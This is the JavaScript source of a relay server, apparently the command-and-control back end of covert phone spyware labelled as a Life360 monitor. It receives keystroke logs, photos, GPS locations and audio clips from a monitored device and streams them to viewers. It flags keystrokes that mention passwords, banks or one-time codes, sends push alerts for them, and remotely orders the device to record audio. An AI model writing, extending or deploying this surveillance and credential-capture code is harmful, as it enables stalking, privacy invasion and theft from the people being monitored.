import express from 'express';
import http from 'http';
import crypto from 'crypto';
import fs from 'fs';
import path from 'path';
import { WebSocketServer } from 'ws';

const DEVICE  = process.env.DEVICE_TOKEN  || '';
const VIEWER  = process.env.VIEWER_TOKEN  || '';
const CONTROL = process.env.CONTROL_TOKEN || VIEWER;
const NTFY    = process.env.NTFY || '';
const HOST    = process.env.HOST || '0.0.0.0';
const PORT    = Number(process.env.PORT || 8080);

for (const [k, v] of [['DEVICE_TOKEN', DEVICE], ['VIEWER_TOKEN', VIEWER]]) {
  if (!v || v.startsWith('CHANGE_ME')) {
    console.error(`FATAL: ${k} unset or placeholder. Run configure.sh, then start-relay.sh.`);
    process.exit(1);
  }
}

const MASTER = crypto.createHash('sha256').update(DEVICE).digest();
const CLIP_DIR = 'clips';
const STATE_FILE = '.relay-state.json';
fs.mkdirSync(CLIP_DIR, { recursive: true });

const app = express();
app.use(express.static('public'));
const server = http.createServer(app);
const wss = new WebSocketServer({ server });

let device = null;
const viewers = new Set();
const state = { photo: null, gps: null, keys: [], alerts: [], clips: [], settings: {}, online: false, health: {} };
const last = [0n, 0n, 0n, 0n];

let downCount = 0n;
let stateStale = true;
try {
  const s = JSON.parse(fs.readFileSync(STATE_FILE, 'utf8'));
  if (s && s.downCount) downCount = BigInt(s.downCount);
  if (s && Array.isArray(s.last)) s.last.forEach((v, i) => { if (i < 4 && v) last[i] = BigInt(v); });
  stateStale = Date.now() - fs.statSync(STATE_FILE).mtimeMs > 86400000;
} catch {}
if (downCount === 0n) downCount = BigInt(Date.now());
if (stateStale) for (let i = 0; i < 4; i++) last[i] = 0n;
const saveDown = () => { try { fs.writeFileSync(STATE_FILE, JSON.stringify({ downCount: downCount.toString(), last: last.map(String) })); } catch {} };
let saveT2 = null;
const bumpSave = () => { if (!saveT2) saveT2 = setTimeout(() => { saveT2 = null; saveDown(); }, 2000); };
let saveTimer = null;
const bumpDown = () => { downCount += 1n; if (!saveTimer) saveTimer = setTimeout(() => { saveTimer = null; saveDown(); }, 2000); };

const bearer = (req) => { const h = (req.get ? req.get('authorization') : req.headers?.authorization) || ''; return String(h).replace(/^Bearer[ ]+/i, ''); };

const derive = (dir, n) => {
  const salt = Buffer.alloc(9);
  salt[0] = dir;
  salt.writeBigUInt64BE(BigInt(n), 1);
  return Buffer.from(crypto.hkdfSync('sha256', MASTER, salt, 'l360.v2', 32));
};

const dec = (s) => {
  try {
    const b = Buffer.from(s, 'base64');
    if (b.length < 37) return null;
    const dir = b[0];
    if (dir > 3) return null;
    const n = b.readBigUInt64BE(1);
    if (n <= last[dir] && last[dir] - n < 1000000000n) return null;
    const iv = b.subarray(9, 21), tag = b.subarray(b.length - 16), ct = b.subarray(21, b.length - 16);
    const d = crypto.createDecipheriv('aes-256-gcm', derive(dir, Number(n)), iv);
    d.setAuthTag(tag);
    const json = JSON.parse(Buffer.concat([d.update(ct), d.final()]).toString());
    last[dir] = n > last[dir] ? n : last[dir];
    bumpSave();
    return { dir, json };
  } catch { return null; }
};

const enc = (o) => {
  bumpDown();
  const iv = crypto.randomBytes(12);
  const c = crypto.createCipheriv('aes-256-gcm', derive(1, Number(downCount)), iv);
  const ct = Buffer.concat([c.update(JSON.stringify(o)), c.final()]);
  const head = Buffer.alloc(9); head[0] = 1; head.writeBigUInt64BE(downCount, 1);
  return Buffer.concat([head, iv, ct, c.getAuthTag()]).toString('base64');
};

const clipKey = (name) => Buffer.from(crypto.hkdfSync('sha256', MASTER, Buffer.from('clip:' + name), 'l360.clip', 32));

function push(title, body, prio = 'default') {
  if (!NTFY) return;
  fetch(NTFY, { method: 'POST', headers: { Title: title, Priority: prio, Tags: 'eyes' }, body }).catch(() => {});
}

const online = (v) => { if (state.online !== v) { state.online = v; viewers.forEach(w => w.readyState === 1 && w.send(JSON.stringify({ type: 'status', online: v }))); } };

app.get('/health', (req, res) => {
  const t = bearer(req) || String(req.query.t || '');
  if (t !== DEVICE && t !== VIEWER && t !== CONTROL) return res.status(403).end();
  res.json({ ok: true, device: !!device, deviceReady: device?.readyState === 1, viewers: viewers.size, down: downCount.toString(), up: last[0].toString(), health: state.health, settings: state.settings, alerts: state.alerts.length, clipsBytes: state.clips.reduce((n, c) => n + (c.bytes || 0), 0) });
});

const diag = [];
const geoCache = new Map();

app.post('/diag', express.json({ limit: '8kb' }), (req, res) => {
  if (bearer(req) !== DEVICE) return res.status(403).end();
  const line = String(req.body?.line || '').slice(0, 400);
  if (!line) return res.status(204).end();
  diag.unshift({ at: Math.floor(Date.now() / 1000), line });
  if (diag.length > 200) diag.pop();
  res.status(200).end();
});

app.get('/diag', (req, res) => {
  const t = bearer(req) || String(req.query.t || '');
  if (t !== DEVICE && t !== VIEWER && t !== CONTROL) return res.status(403).end();
  res.json({ lines: diag });
});

app.get('/geo', async (req, res) => {
  const t = bearer(req) || String(req.query.t || '');
  if (t !== DEVICE && t !== VIEWER && t !== CONTROL) return res.status(403).end();
  const lat = String(req.query.lat || ''), lon = String(req.query.lon || '');
  if (!lat || !lon) return res.status(400).end();
  const key = lat + ',' + lon;
  if (geoCache.has(key)) return res.json({ display_name: geoCache.get(key) });
  try {
    const r = await fetch('https://nominatim.openstreetmap.org/reverse?format=jsonv2&zoom=18&addressdetails=1&lat='
      + encodeURIComponent(lat) + '&lon=' + encodeURIComponent(lon),
      { headers: { 'User-Agent': 'life360-monitor' }, signal: AbortSignal.timeout(4000) });
    const j = await r.json();
    const name = String(j.display_name || '');
    if (name) { if (geoCache.size > 500) geoCache.clear(); geoCache.set(key, name); }
    res.json({ display_name: name });
  } catch { res.status(500).end(); }
});

app.post('/upload', express.raw({ type: '*/*', limit: '20mb' }), (req, res) => {
  if (bearer(req) !== DEVICE) return res.status(403).end();
  const name = path.basename(String(req.query.name || `clip-${Date.now()}.wav`));
  try {
    const b = req.body;
    const iv = b.subarray(0, 12), tag = b.subarray(b.length - 16), ct = b.subarray(12, b.length - 16);
    const d = crypto.createDecipheriv('aes-256-gcm', clipKey(name), iv);
    d.setAuthTag(tag);
    const plain = Buffer.concat([d.update(ct), d.final()]);
    fs.writeFileSync(path.join(CLIP_DIR, name), plain);
    const clip = { type: 'clip', name, seconds: Number(req.query.seconds) || 0,
                   session: String(req.query.session || '-'), bytes: plain.length, at: Date.now(),
                   url: `/clips/${encodeURIComponent(name)}?t=${VIEWER}` };
    state.clips.unshift(clip);
    state.clips = state.clips.slice(0, 500);
    viewers.forEach(v => v.readyState === 1 && v.send(JSON.stringify(clip)));
    res.status(200).end();
  } catch { res.status(400).end(); }
});

app.post('/keys', express.json({ limit: '256kb' }), (req, res) => {
  if (bearer(req) !== DEVICE) return res.status(403).end();
  const lines = Array.isArray(req.body?.lines) ? req.body.lines.map(String).slice(0, 50) : [];
  if (!lines.length) return res.status(204).end();
  state.keys = lines.concat(state.keys).slice(0, 2000);
  const m = { type: 'keys', lines, at: Date.now() };
  viewers.forEach(v => v.readyState === 1 && v.send(JSON.stringify(m)));
  const kws = (Array.isArray(state.settings.keywords) && state.settings.keywords.length) ? state.settings.keywords : ['password', 'bank', 'code', 'otp'];
  for (const l of lines) for (const k of kws) {
    if (!String(l).toLowerCase().includes(String(k).toLowerCase())) continue;
    const a = { type: 'alert', title: 'Keyword: ' + k, reason: l, feature: 'keywordTriggers', ok: true, at: Math.floor(Date.now() / 1000) };
    state.alerts.unshift(a); state.alerts = state.alerts.slice(0, 200);
    viewers.forEach(v => v.readyState === 1 && v.send(JSON.stringify(a)));
    push(a.title, l);
    if (device && device.readyState === 1) device.send(enc({ type: 'cmd', cmd: 'listen', seconds: 120 }));
  }
  res.status(200).end();
});

app.get('/clips/:name', (req, res) => {
  const t = bearer(req) || String(req.query.t || '');
  if (![VIEWER, CONTROL, DEVICE].includes(t)) return res.status(403).end();
  const p = path.join(CLIP_DIR, path.basename(req.params.name));
  if (!fs.existsSync(p)) return res.status(404).end();
  res.type('audio/wav').send(fs.readFileSync(p));
});

const alive = new WeakMap();

wss.on('connection', (ws, req) => {
  const tok = new URL(req.url, 'http://x').searchParams.get('token') || bearer(req);
  const isDevice = tok === DEVICE;
  const canControl = isDevice || tok === CONTROL;
  if (!isDevice && tok !== VIEWER && tok !== CONTROL) {
    ws.send(JSON.stringify({ type: 'status', online: false, note: 'bad token' }));
    return ws.close(4001, 'bad token');
  }

  alive.set(ws, true);
  ws.on('pong', () => alive.set(ws, true));

  if (isDevice) {
    if (device && device.readyState === 1) { try { device.close(4000, 'superseded'); } catch {} }
    device = ws; online(true);
    console.log('device connected');
    const bools = {}, scalars = {};
    for (const [k, v] of Object.entries(state.settings)) {
      if (typeof v === 'boolean') bools[k] = v; else scalars[k] = v;
    }
    ws.send(enc({ type: 'settings', values: bools, ...scalars }));
    ws.on('close', () => { if (device === ws) { device = null; online(false); console.log('device gone'); } });
  } else {
    viewers.add(ws);
    ws.on('close', () => viewers.delete(ws));
    ws.send(JSON.stringify({ type: 'snapshot', ...state }));
  }

  ws.on('message', (data, isBinary) => {
    if (isDevice) {
      if (isBinary) { viewers.forEach(v => v.readyState === 1 && v.send(data)); return; }
      const r = dec(data.toString());
      if (!r) return;
      const m = r.json;
      if (m.type === 'photo') state.photo = m.b64;
      if (m.type === 'gps' || m.type === 'loc') state.gps = m;
      if (m.type === 'keys') state.keys = m.lines;
      if (m.type === 'settings') Object.assign(state.settings, m.values || {});
      if (m.type === 'alert') {
        if (m.feature) state.health[m.feature] = m.ok ? '' : (m.reason || '');
        state.alerts.unshift(m);
        state.alerts = state.alerts.slice(0, 200);
        if (m.push !== false) push(m.title || 'Alert', `${m.feature || ''} - ${m.reason || ''}`, m.ok === false ? 'high' : 'default');
      }
      viewers.forEach(v => v.readyState === 1 && v.send(JSON.stringify(m)));
      return;
    }
    if (!canControl) return;
    let m; try { m = JSON.parse(data.toString()); } catch { return; }
    if (m.type === 'settings') {
      Object.assign(state.settings, m.values || {});
      for (const [k, v] of Object.entries(m)) if (k !== 'type' && k !== 'values') state.settings[k] = v;
    }
    if (device && device.readyState === 1) device.send(enc(m));
    else ws.send(JSON.stringify({ type: 'status', online: false, note: 'no device connected' }));
    viewers.forEach(v => v.readyState === 1 && v.send(JSON.stringify(m)));
  });
});

setInterval(() => {
  wss.clients.forEach(ws => {
    if (alive.get(ws) === false) return ws.terminate();
    alive.set(ws, false);
    try { ws.ping(); } catch { ws.terminate(); }
  });
}, 20000);

setInterval(() => {
  const days = state.settings.clipRetentionDays || 7;
  const cut = Date.now() - days * 86400000;
  fs.readdir(CLIP_DIR, (_, files) => (files || []).forEach(f => {
    const p = path.join(CLIP_DIR, f);
    fs.stat(p, (_, st) => { if (st && st.mtimeMs < cut) fs.unlink(p, () => {}); });
  }));
  state.clips = state.clips.filter(c => c.at > cut);
}, 3600000);

const shutdown = () => { saveDown(); process.exit(0); };
process.on('SIGINT', shutdown);
process.on('SIGTERM', shutdown);

const listen = (attempt = 0) => {
  server.once('error', (e) => {
    if (e.code === 'EADDRINUSE' && attempt < 12) {
      const wait = Math.min(5000 * (attempt + 1), 60000);
      console.log(`port ${PORT} busy, retry ${attempt + 1} in ${wait}ms`);
      setTimeout(() => listen(attempt + 1), wait);
      return;
    }
    console.error('listen failed:', e.message);
    process.exit(1);
  });
  server.listen(PORT, HOST, () =>
    console.log(`relay on ${HOST}:${PORT}  device=${DEVICE.slice(0, 8)}…  viewer=${VIEWER.slice(0, 8)}…`));
};
listen();
